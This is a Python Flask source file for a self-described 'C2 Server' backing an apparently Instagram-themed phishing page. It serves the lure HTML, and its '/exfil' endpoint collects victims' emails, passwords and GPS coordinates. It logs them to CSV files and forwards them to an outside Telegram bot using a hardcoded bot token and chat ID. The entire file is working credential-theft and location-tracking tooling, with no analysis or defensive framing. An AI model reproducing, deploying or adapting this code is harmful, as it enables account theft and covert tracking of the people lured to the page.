# language: Python, file: _server_insta_version.py, target: Render / gunicorn
# Start command: gunicorn _server_insta_version:app --bind 0.0.0.0:$PORT

from flask import Flask, request, jsonify
import requests
import json
import os
import csv
from datetime import datetime

app = Flask(__name__)

# ============================================================
# CONFIG — CHANGE THESE
# ============================================================
TELEGRAM_TOKEN = "8440979863:AAE8OS_UzuvJV6T-sEqC9PuO0TvNUNapur8"
TELEGRAM_CHAT_ID = "8204622013"
# ============================================================

os.makedirs("logs", exist_ok=True)

CREDENTIAL_CSV = os.path.join("logs", "credentials.csv")
if not os.path.exists(CREDENTIAL_CSV):
    with open(CREDENTIAL_CSV, 'w', newline='', encoding='utf-8') as f:
        writer = csv.writer(f)
        writer.writerow(['timestamp', 'email', 'password', 'ip'])

LOCATION_CSV = os.path.join("logs", "locations.csv")
if not os.path.exists(LOCATION_CSV):
    with open(LOCATION_CSV, 'w', newline='', encoding='utf-8') as f:
        writer = csv.writer(f)
        writer.writerow(['timestamp', 'lat', 'lon', 'accuracy', 'source', 'city', 'country', 'ip'])

# ============================================================
# TELEGRAM HELPER
# ============================================================
def send_telegram(message):
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage"
        if len(message) > 4000:
            for i in range(0, len(message), 4000):
                chunk = message[i:i+4000]
                requests.post(url, json={"chat_id": TELEGRAM_CHAT_ID, "text": chunk, "parse_mode": "HTML"}, timeout=5)
        else:
            requests.post(url, json={"chat_id": TELEGRAM_CHAT_ID, "text": message, "parse_mode": "HTML"}, timeout=5)
        print("[✓] Forwarded to Telegram")
        return True
    except Exception as e:
        print(f"[!] Telegram error: {e}")
        return False

# ============================================================
# CORS MIDDLEWARE
# ============================================================
@app.after_request
def add_cors(response):
    response.headers['Access-Control-Allow-Origin'] = '*'
    response.headers['Access-Control-Allow-Methods'] = 'GET, POST, OPTIONS'
    response.headers['Access-Control-Allow-Headers'] = 'Content-Type, Accept, X-Requested-With'
    response.headers['Access-Control-Allow-Credentials'] = 'true'
    return response

# ============================================================
# PAGE ROUTE — serves the lure HTML from the same origin
# ============================================================
@app.route('/page', methods=['GET'])
def page():
    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'index_insta_version.html')
    with open(path, 'r', encoding='utf-8') as f:
        return f.read(), 200, {'Content-Type': 'text/html'}

# ============================================================
# MAIN ROUTE
# ============================================================
@app.route('/exfil', methods=['GET', 'POST', 'OPTIONS'])
def exfil():
    if request.method == 'OPTIONS':
        return '', 200

    try:
        if request.method == 'GET':
            data = request.args.to_dict()
        elif request.is_json:
            try:
                data = request.get_json(force=True, silent=True) or {}
            except Exception:
                data = {}
        else:
            try:
                data = request.form.to_dict()
            except Exception:
                data = {'raw': request.data.decode('utf-8', errors='ignore')}

        ip = request.headers.get('X-Forwarded-For', request.remote_addr)
        if ip and ',' in ip:
            ip = ip.split(',')[0].strip()
        data['ip'] = ip
        data['timestamp'] = datetime.now().isoformat()

        data_type = data.get('type', 'unknown')
        print(f"[+] Data: {data_type} from {ip}")

        # ============================================================
        # 1. CREDENTIALS
        # ============================================================
        if data_type == 'credentials':
            email = data.get('email', '')
            password = data.get('pass', '')

            with open(CREDENTIAL_CSV, 'a', newline='', encoding='utf-8') as f:
                writer = csv.writer(f)
                writer.writerow([data['timestamp'], email, password, ip])

            msg = f"🔐 <b>Credentials</b>\n"
            msg += f"📧 Email: <code>{email}</code>\n"
            msg += f"🔑 Password: <code>{password}</code>\n"
            msg += f"🌐 IP: {ip}\n"
            msg += f"🕐 Time: {data['timestamp']}"

            send_telegram(msg)
            print(f"[✓] Credentials: {email}")
            return jsonify({"status": "OK"}), 200

        # ============================================================
        # 2. LOCATION
        # ============================================================
        if data_type == 'location':
            lat = data.get('lat')
            lon = data.get('lon')
            accuracy = data.get('accuracy', '')
            source = data.get('source', 'gps')
            city = data.get('city', '')
            country = data.get('country', '')

            with open(LOCATION_CSV, 'a', newline='', encoding='utf-8') as f:
                writer = csv.writer(f)
                writer.writerow([data['timestamp'], lat, lon, accuracy, source, city, country, ip])

            msg = f"📍 <b>Location</b>\n"
            msg += f"🗺️ Lat: <code>{lat}</code>\n"
            msg += f"🗺️ Lon: <code>{lon}</code>\n"
            msg += f"📏 Accuracy: {accuracy}\n"
            msg += f"📡 Source: {source}"
            if city or country:
                msg += f"\n🏙️ {city}, {country}"
            msg += f"\n🔗 https://www.google.com/maps?q={lat},{lon}"

            send_telegram(msg)
            return jsonify({"status": "OK"}), 200

        # ============================================================
        # 3. TEST
        # ============================================================
        if data_type == 'test':
            msg = data.get('message', 'No message')
            send_telegram(f"🧪 Test message: {msg}")
            return jsonify({"status": "OK", "message": "Test received"}), 200

        # ============================================================
        # 4. DEFAULT
        # ============================================================
        send_telegram(f"📨 <b>Data</b>\n<pre>{json.dumps(data, indent=2)[:2000]}</pre>")
        return jsonify({"status": "OK"}), 200

    except Exception as e:
        error_msg = str(e)
        print(f"[!] Error: {error_msg}")
        send_telegram(f"[!] Server error: {error_msg}")
        return jsonify({"status": "ERROR", "message": error_msg}), 500

# ============================================================
# PING ROUTE — UptimeRobot target
# ============================================================
@app.route('/ping', methods=['GET', 'OPTIONS'])
def ping():
    if request.method == 'OPTIONS':
        return '', 200
    return jsonify({"status": "PONG"}), 200

# ============================================================
# HOME ROUTE
# ============================================================
@app.route('/', methods=['GET'])
def home():
    return jsonify({
        "status": "C2 Server Running",
        "version": "4.2",
        "endpoints": ["/ping", "/exfil", "/page"],
        "features": ["credentials", "location"]
    }), 200

# ============================================================
# MAIN ENTRY POINT — local run only; Render uses gunicorn
# ============================================================
if __name__ == "__main__":
    port = int(os.environ.get("PORT", 8080))
    print("=" * 60)
    print("  🚀 C2 SERVER v4.2 - CREDENTIALS + LOCATION")
    print("=" * 60)
    print(f"  ✅ Listening on: http://0.0.0.0:{port}")
    print("=" * 60)
    app.run(host="0.0.0.0", port=port, debug=False)
